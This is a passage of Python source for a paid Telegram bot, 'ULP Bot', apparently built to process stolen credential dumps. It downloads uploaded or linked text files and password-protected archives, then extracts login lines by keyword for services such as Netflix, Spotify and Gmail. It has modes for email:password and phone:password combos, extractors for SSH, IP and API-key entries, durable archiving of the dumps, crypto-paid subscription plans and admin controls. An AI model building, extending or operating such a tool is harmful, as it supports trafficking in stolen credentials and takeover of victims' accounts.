        target = target.split("://", 1)[1].split("/")[0]
    target = target.lower().lstrip("@")
    fname = ctx.user_data.get("file_name", "file.txt")
    await _run_sniper(msg, ctx, uid, target, fname)


async def on_document(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    gate = _access_gate(uid)
    if gate:
        await reply_html(update.message, gate)
        return
    if not is_authorised(uid):
        if _state(ctx) == S.COLLECT_FILES:
            await send_plans(update.message, note="📂 Batch files is a subscriber feature.")
            return
        if not try_consume_free_use(uid):
            await send_plans(update.message,
                             note="🚫 You've used your free extraction for today.")
            return
        await update.message.reply_text(
            "🆓 Free use for today — processing. Upgrade with /buy for unlimited.")

    doc  = update.message.document
    name = doc.file_name or "file"

    file_size = doc.file_size or 0

    # ── /batchfiles collect mode ───────────────────────────────────────────
    if _state(ctx) == S.COLLECT_FILES:
        queue = ctx.user_data.setdefault("batchfiles_queue", [])
        queue.append({
            "file_id":   doc.file_id,
            "name":      name,
            "size":      file_size,
            "chat_id":   update.effective_chat.id,
            "msg_id":    update.message.message_id,
        })
        n = len(queue)
        size_mb = file_size / 1_048_576
        total_mb = sum(f["size"] for f in queue) / 1_048_576
        await update.message.reply_markdown(
            f"✅ File {n} added: *{name}* (`{size_mb:.0f} MB`)\n"
            f"📦 Total collected: `{n}` file(s) — `{total_mb:.0f} MB`\n\n"
            f"Send more files or type /done to start extracting."
        )
        return

    # Guard: don't silently wipe an active batch.
    if _in_batch(ctx):
        await update.message.reply_text(
            "⚠️ You have an active batch in progress.\n"
            "Use /cancel to stop it first, then send the new file."
        )
        return

    # ── previous session still in its keyword loop? archive its ULP first ──
    if _state(ctx) == S.WAIT_KEYWORD:
        await _persist_session_ulps(ctx, uid)

    _reset(ctx)
    tmp   = _make_tmp(ctx)
    fpath = os.path.join(tmp, name)

    # ── Disk-space guard ──────────────────────────────────────────────────────
    if file_size:
        space_err = _check_disk_space(file_size)
        if space_err:
            await update.message.reply_markdown(space_err)
            return

    if file_size > MAX_TG_FILE:
        # Large file — ask for keywords FIRST, download only when we know what to extract
        ctx.user_data["pending_tg_id"]      = doc.file_id
        ctx.user_data["pending_tg_name"]    = name
        ctx.user_data["pending_tg_size"]    = file_size
        ctx.user_data["pending_tg_chat_id"] = update.effective_chat.id
        ctx.user_data["pending_tg_msg_id"]  = update.message.message_id
        # Forward source — lets user client download directly from origin channel
        # PTB v20: forward info is in forward_origin (MessageOriginChannel)
        _fwd_origin = getattr(update.message, "forward_origin", None)
        if _fwd_origin and getattr(_fwd_origin, "chat", None):
            ctx.user_data["pending_tg_fwd_chat_id"] = _fwd_origin.chat.id
            ctx.user_data["pending_tg_fwd_msg_id"]  = getattr(_fwd_origin, "message_id", None)
        else:
            ctx.user_data["pending_tg_fwd_chat_id"] = None
            ctx.user_data["pending_tg_fwd_msg_id"]  = None
        _set_state(ctx, S.WAIT_KEYWORD)
        await reply_html(update.message, card("box", esc(name), (
            f"{e('chart')} <b>Size</b>  <code>{file_size/1_048_576:.0f} MB</code>"
            f"  ·  {e('note')} <b>Free</b>  <code>{_disk_free()}</code>\n\n"
            f"{e('search')} <b>Which keywords should I extract?</b>\n"
            f"{e('idea')} <i>One or more, comma-separated:</i>\n"
            f"<code>netflix, spotify, gmail.com</code>\n"
            f"{e('settings')} <i>Special:</i> <code>ip</code> · <code>ssh</code> · <code>api</code>\n"
            f"{e('hourglass')} <i>I'll download and extract in one step.</i>")))
        return
    else:
        # Small file — standard Bot API
        await ctx.bot.send_chat_action(update.effective_chat.id, ChatAction.TYPING)
        try:
            tg = await doc.get_file()
            await tg.download_to_drive(fpath)
        except Exception as exc:
            await update.message.reply_text(f"❌ Could not download file from Telegram: {exc}")
            _reset(ctx)
            return

    await _handle_input(update, ctx, fpath, name, file_size or os.path.getsize(fpath))


# ── admin panel guided flows (text input) ────────────────────────────────────

def _parse_user_id(text: str) -> int | None:
    try:
        return int(text.strip().split()[0])
    except (ValueError, IndexError):
        return None


async def _handle_admin_text(update, ctx, text: str, state: str) -> bool:
    """Handle admin panel text prompts. Returns True if the message was consumed."""
    uid = update.effective_user.id
    msg = update.message

    if state == S.ADM_GIVE_ID:
        target = _parse_user_id(text)
        _set_state(ctx, S.IDLE)
        if not target:
            await msg.reply_text("⚠️ Send a numeric user ID, or /cancel.")
            return True
        ctx.user_data["adm_target"] = target
        rows = []
        for code, pl in plans.PLANS.items():
            em = _PLAN_EMOJI.get(code, "💎")
            rows.append([InlineKeyboardButton(
                f"{em} {pl['label']} — ${pl['price']}",
                callback_data=f"adm:giveplan:{target}:{code}")])
        rows.append([InlineKeyboardButton("👑 Lifetime ♾️",
                                          callback_data=f"adm:giveplan:{target}:lifetime")])
        rows.append([InlineKeyboardButton("🔙 Back 🔙", callback_data="adm:back")])
        await reply_html(msg,
            f"{e('gift')} Grant plan to <code>{target}</code> — pick one 👇",
            reply_markup=InlineKeyboardMarkup(rows))
        return True

    if state == S.ADM_REVOKE_ID:
        target = _parse_user_id(text)
        _set_state(ctx, S.IDLE)
        if not target:
            await msg.reply_text("⚠️ Send a numeric user ID, or /cancel.")
            return True
        ok = revoke_access(target)
        await reply_html(msg,
            f"{e('ok') if ok else e('no')} "
            f"{'🗑️ Removed access for' if ok else 'ℹ️ No access record for'} "
            f"<code>{target}</code>.")
        await cmd_admin(update, ctx)
        return True

    if state == S.ADM_BAN_ID:
        target = _parse_user_id(text)
        _set_state(ctx, S.IDLE)
        if not target:
            await msg.reply_text("⚠️ Send a numeric user ID, or /cancel.")
            return True
        if is_admin(target):
            await msg.reply_text("⛔ You can't ban an admin.")
            return True
        ban_user(target, by=uid)
        try:
            await send_html(ctx.bot, target,
                f"{e('ban')} <b>You have been banned</b> from ⚡ ULP Bot.")
        except Exception:
            pass
        await reply_html(msg, f"{e('ban')} ⛔ Banned <code>{target}</code>.")
        await cmd_admin(update, ctx)
        return True

    if state == S.ADM_UNBAN_ID:
        target = _parse_user_id(text)
        _set_state(ctx, S.IDLE)
        if not target:
            await msg.reply_text("⚠️ Send a numeric user ID, or /cancel.")
            return True
        ok = unban_user(target)
        await reply_html(msg,
            f"{e('ok') if ok else e('no')} "
            f"{'✅ Unbanned' if ok else 'ℹ️ Not banned:'} <code>{target}</code>.")
        await cmd_admin(update, ctx)
        return True

    if state == S.ADM_BROADCAST:
        _set_state(ctx, S.IDLE)
        if text.lower() in ("/cancel", "cancel"):
            await msg.reply_text("❌ Broadcast cancelled.")
            return True
        ctx.user_data["adm_broadcast"] = text
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton("📣 Send to ALL users ✅", callback_data="adm:bcast_yes")],
            [InlineKeyboardButton("❌ Cancel ✖️", callback_data="adm:bcast_no")],
        ])
        await reply_html(msg,
            f"{e('mega')} <b>Preview:</b>\n\n{esc(text)}\n\n"
            f"{e('users')} This will go to <b>all bot users</b>. Send it?",
            reply_markup=kb)
        return True

    if state == S.ADM_ADDR:
        coin = ctx.user_data.pop("adm_addr_coin", None)
        _set_state(ctx, S.IDLE)
        if not coin:
            await msg.reply_text("⚠️ Something went wrong. Try again from /admin.")
            return True
        if text.lower() in ("/cancel", "cancel"):
            await reply_html(msg, f"❌ Cancelled — {coin} address unchanged.")
            return True
        # Basic sanity: not empty, not suspiciously short
        new_addr = text.strip()
        if len(new_addr) < 10:
            await reply_html(msg,
                f"⚠️ That doesn't look like a valid address (too short).\n"
                f"Send the new <b>{coin}</b> address again, or /cancel.")
            ctx.user_data["adm_addr_coin"] = coin
            _set_state(ctx, S.ADM_ADDR)
            return True
        plans.set_address(coin, new_addr)
        # Update LTC_ADDRESS module-level var in case it's LTC
        if coin == "LTC":
            plans.LTC_ADDRESS = new_addr
        await reply_html(msg,
            f"{e('ok')} ✅ <b>{coin} address updated:</b>\n"
            f"<code>{esc(new_addr)}</code>\n\n"
            f"<i>All new invoices will use this address.</i>")
        # Notify other admins
        await _notify_admins(ctx.bot,
            f"{e('money')} <b>Crypto address changed</b>\n"
            f"<b>{coin}</b> → <code>{esc(new_addr)}</code>\n"
            f"Changed by admin <code>{uid}</code>")
        return True

    return False


async def _do_broadcast(bot, text: str, admin_id: int):
    """Send a broadcast to every known user; report the result to the admin."""
    ids = all_user_ids()
    ok, fail = 0, 0
    for uid in ids:
        try:
            await send_html(bot, uid,
                f"{e('mega')} <b>📣 Announcement</b>\n\n{esc(text)}")
            ok += 1
        except Exception:
            fail += 1
        await asyncio.sleep(0.05)  # stay under flood limits
    try:
        await send_html(bot, admin_id,
            f"{e('mega')} <b>Broadcast done</b> ✅\n"
            f"{e('ok')} Delivered: <b>{ok}</b> · {e('no')} Failed: <b>{fail}</b>")
    except Exception:
        pass


async def on_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    text  = update.message.text.strip()
    state = _state(ctx)

    uid = update.effective_user.id

    # ── global access gate: banned / maintenance ──────────────────────────
    gate = _access_gate(uid)
    if gate:
        await reply_html(update.message, gate)
        return

    # Login flow interception (phone → code → 2FA) — before any other routing
    if uid in _login_pending:
        await _handle_login_code(update, text)
        return

    # Session-connect flow: user pasted a session string after /connect
    if uid in _connect_pending:
        if text.startswith("/"):
            _connect_pending.discard(uid)   # they typed a command instead — drop the prompt
        else:
            await _import_session(update, uid, text)
            return

    # ── admin panel guided input ──────────────────────────────────────────
    if is_admin(uid) and await _handle_admin_text(update, ctx, text, state):
        return

    # Allow /redeem even as plain text if user forgot the slash
    if not is_authorised(uid):
        _is_url = text.startswith(("http://", "https://"))
        _is_multi = _is_url and ";" in text
        if _is_multi:
            await send_plans(update.message, note="📋 Batch links is a subscriber feature.")
            return
        if state in (S.WAIT_KEYWORD, S.WAIT_PASS, S.COLLECT_FILES):
            pass  # continuing a job already counted this session — allow
        elif _is_url:
            if not try_consume_free_use(uid):
                await send_plans(update.message,
                                 note="🚫 You've used your free extraction for today.")
                return
            await update.message.reply_text(
                "🆓 Free use for today. Upgrade with /buy for unlimited.")
        else:
            await send_plans(update.message, note=(
                "🔐 Send a `.txt`/archive file or a direct link to use your "
                "free daily extraction, or pick a plan:"))
            return

    # URL sent while a batch is running → warn instead of silently treating it
    # as a keyword or wiping the batch.  _in_batch() is the reliable check here
    # because the state is typically WAIT_KEYWORD (not BATCH) during keyword
    # selection within a batch.
    if text.startswith(("http://", "https://")) and _in_batch(ctx):
        await update.message.reply_text(
            "⚠️ You have an active batch in progress.\n"
            "Use /cancel to stop it first, then send the new link."
        )
        return

    # Multiple URLs separated by ";" → auto-route as batch (no /batch command needed)
    if text.startswith(("http://", "https://")) and ";" in text and state == S.IDLE:
        urls = [u.strip() for u in text.split(";") if u.strip().startswith(("http://", "https://"))]
        if len(urls) >= 2:
            _reset(ctx)
            ctx.user_data["batch_urls_pending"] = urls
            _set_state(ctx, S.WAIT_KEYWORD)
            await reply_html(update.message, card("list", "LINKS QUEUED", (
                f"{e('link')} <b>{len(urls)} links</b> ready to download\n\n"
                f"{e('search')} <b>Which keywords should I extract from all files?</b>\n"
                f"{e('idea')} <i>One or more, comma-separated:</i>\n\n"
                f"<code>netflix, spotify, gmail.com</code>\n"
                f"{e('settings')} <i>Special:</i> <code>ip</code> · <code>ssh</code> · <code>api</code>")))
            return

    # "resume" text command — resume a pending interrupted download for this user
    if text.lower() == "resume" and state == S.IDLE:
        resumes = ctx.application.bot_data.get("pending_resumes", {})
        # Find any pending resume entry belonging to this user
        match_key = None
        for k, entry in resumes.items():
            if entry.get("user_id") == uid or entry.get("chat_id") == update.effective_chat.id:
                match_key = k
                break
        if match_key is None:
            await update.message.reply_text(
                "ℹ️ No interrupted downloads found for your account.\n"
                "If you restarted the bot after a crash, tap the ▶️ Resume button "
                "in the notification message instead."
            )
            return
        orphan = resumes.pop(match_key)
        ctx.application.bot_data["pending_resumes"] = resumes
        url = orphan["url"]
        fname = orphan["fname"]
        await update.message.reply_text(f"⏳ Resuming download of `{fname}`…",
                                        parse_mode=ParseMode.MARKDOWN)
        _reset(ctx)
        _make_tmp(ctx)
        orphan_tmp = os.path.dirname(orphan["fpath"])
        if os.path.isdir(orphan_tmp):
            ctx.user_data["tmp_dir"] = orphan_tmp
        fpath, fname_dl, fsize = await _do_download(update.message, ctx, url)
        if fpath:
            await _handle_input(update, ctx, fpath, fname_dl, fsize)
        return

    # Single URL → download (only when idle)
    if text.startswith(("http://", "https://")) and state == S.IDLE:
        await _handle_link(update, ctx, text)
        return

    # Archive password received → extract archive and show domain menu
    if state == S.WAIT_PASS:
        ctx.user_data["archive_pass"] = text
        await update.message.reply_text("🔑 Password saved. Extracting archive…")
        await _extract_archive_and_show_menu(update.message, ctx)
        return

    # Keywords (also valid during BATCH state)
    if state in (S.WAIT_KEYWORD,):
        await _process_keywords(update, ctx, text)
        return

    # No active state
    await update.message.reply_markdown(
        "Send a `.txt` file, archive, or download link to get started.\n"
        "Use /help for instructions."
    )


async def _do_download(msg, ctx: ContextTypes.DEFAULT_TYPE, url: str):
    """Download url → local path. Shows progress bar. Returns (fpath, fname, fsize) or None on error."""
    import time as _time
    from downloader import download as dl_download
    _make_tmp(ctx)
    tmp = ctx.user_data["tmp_dir"]
    status = await msg.reply_text("⏳ Downloading…")
    await ctx.bot.send_chat_action(msg.chat.id, ChatAction.UPLOAD_DOCUMENT)
    last_update  = [0]
    _prev        = [0, _time.monotonic()]
    _start       = _time.monotonic()
    _worker_count = [0]   # updated each progress tick; 0 = single-stream
    _cur_mode    = [""]   # mode label captured from on_mode; empty until known

    async def on_mode(label: str):
        _cur_mode[0] = label
        try:
            await status.edit_text(f"⚡ Downloading…  ·  {label}")
        except Exception:
            pass

    async def progress(done, total, worker_speeds=None, worker_statuses=None):
        if worker_statuses:
            _worker_count[0] = len(worker_statuses)
        now = asyncio.get_event_loop().time()
        if now - last_update[0] < PROGRESS_UPDATE_INTERVAL:
            return
        last_update[0] = now
        txt = _progress_text(done, total, _start, _prev, worker_speeds, worker_statuses,
                             mode_label=_cur_mode[0])
        try:
            await status.edit_text(txt)
        except RetryAfter:
            pass
        except Exception:
            pass

    chat_id = msg.chat.id
    user_id = msg.from_user.id if msg.from_user else chat_id
    try:
        async with vip_gate(user_id):
            fpath = await dl_download(url, tmp, progress, mode_cb=on_mode,
                                      user_id=user_id, chat_id=chat_id)
    except Exception as e:
        await status.edit_text(f"❌ Download failed: {e}")
        return None, None, None

    fname   = os.path.basename(fpath)
    fsize   = os.path.getsize(fpath)
    elapsed = _time.monotonic() - _start
    speed   = fsize / max(elapsed, 0.01)

    # Archive the source ULP to durable storage now (temp dir gets wiped later).
    try:
        await _persist_one_file(ctx, user_id, fpath, fname)
    except Exception as exc:
        logger.warning("ULP store failed (%s): %s", fname, exc)

    await status.edit_text(f"⏳ {_bar(100)}  {fsize/1_048_576:.1f}/{fsize/1_048_576:.1f} MB")
    await asyncio.sleep(DONE_BAR_PAUSE)

    summary = f"✅ Downloaded: `{fname}`  ({_fmt_size(fsize)}) — {_eta_str(elapsed)} at {_fmt_speed(speed)}"
    if _worker_count[0] > 1:
        summary += f" using {_worker_count[0]} workers"
    await status.edit_text(summary, parse_mode=ParseMode.MARKDOWN)
    return fpath, fname, fsize


async def _handle_link(update: Update, ctx: ContextTypes.DEFAULT_TYPE, url: str):
    if _in_batch(ctx):
        await update.message.reply_text(
            "⚠️ You have an active batch in progress.\n"
            "Use /cancel to stop it first, then send the new link."
        )
        return

    _reset(ctx)
    _make_tmp(ctx)

    # Detect archive from URL path (before download)
    url_fname = url.split("?")[0].split("/")[-1]
    if is_archive(url_fname):
        # Archive link — download immediately then handle (password flow)
        fpath, fname, fsize = await _do_download(update.message, ctx, url)
        if not fpath:
            _reset(ctx)
            return
        await _handle_input(update, ctx, fpath, fname, fsize)
        return

    # Non-archive (TXT / unknown) — ask for keywords BEFORE downloading
    ctx.user_data["pending_url"] = url
    _set_state(ctx, S.WAIT_KEYWORD)
    await reply_html(update.message, card("link", "LINK RECEIVED", (
        f"{e('search')} <b>Which keywords should I extract?</b>\n"
        f"{e('idea')} <i>One or more, comma-separated:</i>\n"
        f"<code>netflix, spotify, gmail.com</code>\n"
        f"{e('settings')} <i>Special:</i> <code>ip</code> · <code>ssh</code> · <code>api</code>\n"
        f"{e('hourglass')} <i>I'll download and extract in one step.</i>")))


async def _download_and_show_batch_file(msg, ctx: ContextTypes.DEFAULT_TYPE, url: str):
    """Download one URL in a batch context and show its domain menu."""
    import time as _time
    from downloader import download as dl_download

    current = ctx.user_data.get("batch_current", 1)
    total   = ctx.user_data.get("batch_total", 1)

    tmp = _make_tmp(ctx)
    last_update   = [0]
    _start        = _time.monotonic()
    _prev         = [0, _time.monotonic()]
    _worker_count = [0]   # updated each progress tick; 0 = single-stream
    _cur_mode     = [""]  # mode label captured from on_mode; empty until known
    status_msg    = await msg.reply_text(
        f"⏳ Downloading…  ·  [{current}/{total}]"
    )

    async def on_mode(label: str):
        _cur_mode[0] = label
        try:
            await status_msg.edit_text(
                f"⚡ Downloading  ·  [{current}/{total}]\n{label}")
        except Exception:
            pass

    async def progress(done, tot, worker_speeds=None, worker_statuses=None):
        if worker_statuses:
            _worker_count[0] = len(worker_statuses)
        now = asyncio.get_event_loop().time()
        if now - last_update[0] < PROGRESS_UPDATE_INTERVAL:
            return
        last_update[0] = now
        bar_txt = _progress_text(done, tot, _start, _prev, worker_speeds, worker_statuses,
                                 mode_label=_cur_mode[0])
        txt = f"⚡ Downloading  ·  [{current}/{total}]\n{bar_txt}"
        try:
            await status_msg.edit_text(txt)
        except RetryAfter:
            pass
        except Exception:
            pass

    _chat_id = msg.chat.id
    _user_id = msg.from_user.id if msg.from_user else _chat_id
    try:
        fpath = await dl_download(url, tmp, progress, mode_cb=on_mode,
                                  user_id=_user_id, chat_id=_chat_id)
    except Exception as e:
        await status_msg.edit_text(f"❌ Download failed [{current}/{total}]: {e}")
        await _batch_advance(msg, ctx)
        return

    fname   = os.path.basename(fpath)
    fsize   = os.path.getsize(fpath)
    elapsed = _time.monotonic() - _start
    speed   = fsize / max(elapsed, 0.01)

    await status_msg.edit_text(
        f"⏳ [{current}/{total}] {_bar(100)}  {fsize/1_048_576:.1f}/{fsize/1_048_576:.1f} MB"
    )
    await asyncio.sleep(DONE_BAR_PAUSE)

    await status_msg.edit_text(
        f"✅ Downloaded  ·  [{current}/{total}] {fname}\n"
        f"📦 {_fmt_size(fsize)}  ·  ⚡ {_fmt_speed(speed)}  ·  {_eta_str(elapsed)}"
        + (f"  ·  {_worker_count[0]} workers" if _worker_count[0] > 1 else "")
    )

    ctx.user_data["file_path"] = fpath
    ctx.user_data["file_name"] = fname
    ctx.user_data["source"]    = "txt"

    batch_info = {"current": current, "total": total}

    if is_archive(fname):
        ctx.user_data["source"] = "archive"
        await msg.reply_text(
            f"📦 *{fname}*  ({fsize/1_048_576:.1f} MB)\n\nIs the archive password protected?",
            parse_mode=ParseMode.MARKDOWN,
            reply_markup=_kb_password(batch_info=batch_info),
        )
        return

    try:
        text  = open(fpath, "r", encoding="utf-8", errors="replace").read()
        lines = [l for l in text.splitlines() if l.strip()]
    except Exception as e:
        await msg.reply_text(f"❌ Could not read file: {e}")
        await _batch_advance(msg, ctx)
        return

    if not lines:
        await msg.reply_text(f"⚠️ [{current}/{total}] File is empty — skipping.")
        await _batch_advance(msg, ctx)
        return

    ctx.user_data["lines"] = lines
    await _show_domain_menu(msg, ctx, lines, fname, batch_info=batch_info)


# ── Callback buttons ──────────────────────────────────────────────────────────

async def on_callback(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q    = update.callback_query
    data = q.data
    await _safe_answer(q, )

    # ── global access gate (admin panel callbacks always allowed for admins) ──
    _cb_uid = q.from_user.id
    if not (data.startswith("adm:") and is_admin(_cb_uid)):
        _gate = _access_gate(_cb_uid)
        if _gate:
            try:
                await q.edit_message_text(_gate, parse_mode=ParseMode.HTML)
            except Exception:
                await _safe_answer(q, "⛔ Access denied.", show_alert=True)
            return

    # ── combo mode toggle ──────────────────────────────────────────────────
    if data.startswith("mode_"):
        mode_map = {
            "mode_combo":      "combo",
            "mode_full":       "full",
            "mode_mail_pass":  "mail_pass",
            "mode_user_pass":  "user_pass",
            "mode_id_pass":    "id_pass",
            "mode_phone_pass": "phone_pass",
            "mode_all":        "all",
        }
        mode_key = mode_map.get(data, "combo")
        ctx.user_data["combo_mode"] = mode_key
        try:
            await edit_html(
                q.message,
                _combo_mode_text(mode_key),
                reply_markup=_kb_combo_mode(mode_key),
            )
        except Exception:
            pass
        return

    # ── archive password ───────────────────────────────────────────────────
    if data == "pass_none":
        ctx.user_data["archive_pass"] = None
        await q.edit_message_text("📦 Extracting archive…")
        await _extract_archive_and_show_menu(q.message, ctx)
        return

    if data == "pass_yes":
        _set_state(ctx, S.WAIT_PASS)
        await q.edit_message_text("🔐 Send the archive password:")
        return

    # ── next file in batch ─────────────────────────────────────────────────
    if data == "next_file":
        queue = ctx.user_data.get("batch_queue", [])
        if not queue:
            await ctx.bot.send_message(q.message.chat.id,
                                       "✅ Batch complete — all files processed.")
            _reset(ctx)
            return
        next_url = queue.pop(0)
        ctx.user_data["batch_queue"]    = queue
        ctx.user_data["batch_current"]  = ctx.user_data.get("batch_current", 1) + 1
        await _download_and_show_batch_file(q.message, ctx, next_url)
        return

    # ── extract all combos ────────────────────────────────────────────────
    if data == "extract_all":
        lines   = ctx.user_data.get("lines", [])
        fname   = ctx.user_data.get("file_name", "file.txt")
        full_ln = _mode(ctx) in ("full", "ulp", "all")
        if not lines:
            await ctx.bot.send_message(q.message.chat.id,
                                       "⚠️ File not loaded — send it again.")
            return
        await ctx.bot.send_chat_action(q.message.chat.id, ChatAction.TYPING)
        await _extract_with_progress(q.message, ctx, lines, "ALL", full_ln, fname)
        batch_info = None
        if ctx.user_data.get("batch_queue") is not None:
            batch_info = {
                "current": ctx.user_data.get("batch_current", 1),
                "total":   ctx.user_data.get("batch_total",   1),
            }
        await _show_domain_menu(q.message, ctx, lines, fname, batch_info=batch_info)
        return

    # ── special extractors: IP:Port / API keys ────────────────────────────
    if data in ("extract_ip", "extract_api"):
        lines   = ctx.user_data.get("lines", [])
        fname   = ctx.user_data.get("file_name", "file.txt")
        full_ln = _mode(ctx) in ("full", "ulp", "all")
        if not lines:
            await ctx.bot.send_message(q.message.chat.id,
                                       "⚠️ File not loaded — send it again.")
            return
        await ctx.bot.send_chat_action(q.message.chat.id, ChatAction.TYPING)
        kw = "ip" if data == "extract_ip" else "api"
        await _extract_with_progress(q.message, ctx, lines, kw, full_ln, fname)
        batch_info = None
        if ctx.user_data.get("batch_queue") is not None:
            batch_info = {
                "current": ctx.user_data.get("batch_current", 1),
                "total":   ctx.user_data.get("batch_total",   1),
            }
        await _show_domain_menu(q.message, ctx, lines, fname, batch_info=batch_info)
        return

    # ── done — user finished extracting ───────────────────────────────────
    if data == "done":
        _reset(ctx)
        await q.edit_message_text("👍 Done. Send a new file or link whenever you're ready.")
        return

    # ── resume interrupted download ────────────────────────────────────────
    if data.startswith("resume:"):
        key = data[len("resume:"):]
        resumes = ctx.application.bot_data.get("pending_resumes", {})
        orphan  = resumes.get(key)
        if orphan is None:
            await q.edit_message_text("⚠️ This resume link has already been used or expired.")
            return
        # Ownership check — only the user who started the download may resume it
        requester = q.from_user.id if q.from_user else None
        if orphan.get("user_id") and requester != orphan["user_id"]:
            await _safe_answer(q, "⛔ Only the user who started this download can resume it.",
                           show_alert=True)
            return
        resumes.pop(key)
        ctx.application.bot_data["pending_resumes"] = resumes
        url = orphan["url"]
        await q.edit_message_text(f"⏳ Resuming download of `{orphan['fname']}`…",
                                  parse_mode=ParseMode.MARKDOWN)
        _reset(ctx)
        _make_tmp(ctx)
        # Restore the original tmp_dir so the state file is still on disk
        orphan_tmp = os.path.dirname(orphan["fpath"])
        if os.path.isdir(orphan_tmp):
            ctx.user_data["tmp_dir"] = orphan_tmp
        fpath, fname, fsize = await _do_download(q.message, ctx, url)
        if fpath:
            await _handle_input(update, ctx, fpath, fname, fsize)
        return

    # ── status button (from plans keyboard) ────────────────────────────────
    if data == "status":
        await cmd_plan(update, ctx)
        return

    if data == "goto_plans":
        await send_plans(q.message)
        await _safe_answer(q, )
        return

    if data == "goto_help":
        await cmd_help(update, ctx)
        await _safe_answer(q, )
        return

    if data == "demo:noop":
        await _safe_answer(q, "🎬 Demo button — nothing happens here.", show_alert=False)
        return

    if data == "havekey":
        await _safe_answer(q, )
        await ctx.bot.send_message(
            q.message.chat.id,
            f"{e('key')} <b>Have a key?</b>\n"
            f"Send <code>/redeem YOUR-KEY</code> to activate lifetime access {e('crown')}",
            parse_mode=ParseMode.HTML)
        return

    # ── admin panel actions ──────────────────────────────────────────────
    if data.startswith("adm:"):
        if not is_admin(q.from_user.id):
            await _safe_answer(q, "⛔ Admin only.", show_alert=True)
            return
        action = data[4:]
        back_kb = InlineKeyboardMarkup(
            [[InlineKeyboardButton("🔙 Back to panel 🔙", callback_data="adm:back")]])

        if action == "close":
            try:
                await q.message.delete()
            except Exception:
                pass
            return

        if action == "back":
            await _admin_show_dashboard(q, ctx)
            return

        if action == "stats":
            s = key_stats()
            await q.edit_message_text(
                f"{e('chart')} <b>📊 Bot Statistics 📈</b>\n\n"
                f"{e('money')} Revenue: <b>${s['revenue_usd']:.2f}</b>\n"
                f"{e('trophy')} Paid orders: <b>{s['orders_paid']}</b>\n"
                f"{e('cart')} Open orders: <b>{s['orders_open']}</b>\n"
                f"{e('diamond')} Active VIP: <b>{s['active_paid']}</b>\n"
                f"{e('crown')} Lifetime: <b>{s['lifetime']}</b>\n"
                f"{e('users')} Total users: <b>{s['users']}</b>\n"
                f"{e('key')} Keys used: <b>{s['used']}/{s['total_keys']}</b>",
                parse_mode=ParseMode.HTML, reply_markup=back_kb)
            return

        if action == "orders":
            rows = recent_orders(12)
            if not rows:
                txt = f"{e('box')} No orders yet."
            else:
                st_em = {"paid": "✅", "pending": "⏳", "detected": "👀", "expired": "⌛"}
                lines = ["🧾 <b>Recent orders:</b>", ""]
                for r in rows:
                    em = st_em.get(r["status"], "•")
                    lines.append(
                        f"{em} <code>#{r['order_id']}</code> {esc(str(r['plan']))} "
                        f"${r['usd']:.2f} — <code>{r['user_id']}</code> "
                        f"(<i>{r['status']}</i>)")
                txt = "\n".join(lines)
            await q.edit_message_text(txt, parse_mode=ParseMode.HTML,
                                      reply_markup=back_kb)
            return

        if action == "give":
            _set_state(ctx, S.ADM_GIVE_ID)
            await q.edit_message_text(
                f"{e('gift')} <b>🎁 Give plan</b>\n\n"
                f"Send the user's numeric <b>Telegram ID</b> "
                f"(they can get it with /id).\n"
                f"Send /cancel to abort.",
                parse_mode=ParseMode.HTML, reply_markup=back_kb)
            return

        if action == "revoke":
            _set_state(ctx, S.ADM_REVOKE_ID)
            await q.edit_message_text(
                f"{e('no')} <b>➖ Remove plan</b>\n\n"
                f"Send the user's numeric <b>Telegram ID</b>.\n"
                f"Send /cancel to abort.",
                parse_mode=ParseMode.HTML, reply_markup=back_kb)
            return

        if action == "ban":
            _set_state(ctx, S.ADM_BAN_ID)
            await q.edit_message_text(
                f"{e('ban')} <b>⛔ Ban user</b>\n\n"
                f"Send the user's numeric <b>Telegram ID</b>.\n"
                f"Send /cancel to abort.",
                parse_mode=ParseMode.HTML, reply_markup=back_kb)
            return

        if action == "unban":
            banned = banned_list(20)
            rows = []
            for b in banned:
                rows.append([InlineKeyboardButton(
                    f"✅ {b['user_id']} ♻️",
                    callback_data=f"adm:unbanid:{b['user_id']}")])
            rows.append([InlineKeyboardButton("⌨️ Type ID manually",
                                              callback_data="adm:unbantype")])
            rows.append([InlineKeyboardButton("🔙 Back 🔙", callback_data="adm:back")])
            await q.edit_message_text(
                f"{e('ban')} <b>Banned users</b> ({len(banned)} shown) — "
                f"tap to unban 👇",
                parse_mode=ParseMode.HTML,
                reply_markup=InlineKeyboardMarkup(rows))
            return

        if action == "unbantype":
            _set_state(ctx, S.ADM_UNBAN_ID)
            await q.edit_message_text(
                f"{e('ban')} Send the numeric <b>Telegram ID</b> to unban.",
                parse_mode=ParseMode.HTML, reply_markup=back_kb)
            return

        if action == "banned":
            banned = banned_list(20)
            if not banned:
                txt = f"{e('ok')} No banned users. 🎉"
            else:
                lines = [f"{e('ban')} <b>Banned users:</b>", ""]
                for b in banned:
                    reason = f" — {esc(b['reason'])}" if b.get("reason") else ""
                    lines.append(f"⛔ <code>{b['user_id']}</code>{reason}")
                txt = "\n".join(lines)
            await q.edit_message_text(txt, parse_mode=ParseMode.HTML,
                                      reply_markup=back_kb)
            return

        if action == "vips":
            vips = vip_users(20)
            if not vips:
                txt = f"{e('users')} No VIP users yet."
            else:
                lines = [f"{e('crown')} <b>VIP users</b> 👥", ""]
                for v in vips:
                    exp = "♾️ lifetime" if not v.get("expires_at") else v["expires_at"][:10]
                    lines.append(
                        f"👑 <code>{v['user_id']}</code> — "
                        f"{esc(str(v.get('plan') or ''))} · {exp}")
                txt = "\n".join(lines)
            await q.edit_message_text(txt, parse_mode=ParseMode.HTML,
                                      reply_markup=back_kb)
            return

        if action == "key":
            ks = generate_keys(1)
            await q.edit_message_text(
                f"{e('key')} <b>🔑 New key generated:</b>\n\n<code>{esc(ks[0])}</code>\n\n"
                f"{e('bulb')} Share it — user activates with <code>/redeem {esc(ks[0])}</code>",
                parse_mode=ParseMode.HTML, reply_markup=back_kb)
            return

        if action == "broadcast":
            _set_state(ctx, S.ADM_BROADCAST)
            await q.edit_message_text(
                f"{e('mega')} <b>📣 Broadcast</b>\n\n"
                f"Send the message text to deliver to <b>all users</b>.\n"
                f"Send /cancel to abort.",
                parse_mode=ParseMode.HTML, reply_markup=back_kb)
            return

        if action == "bcast_yes":
            text = ctx.user_data.pop("adm_broadcast", "")
            await q.edit_message_text(
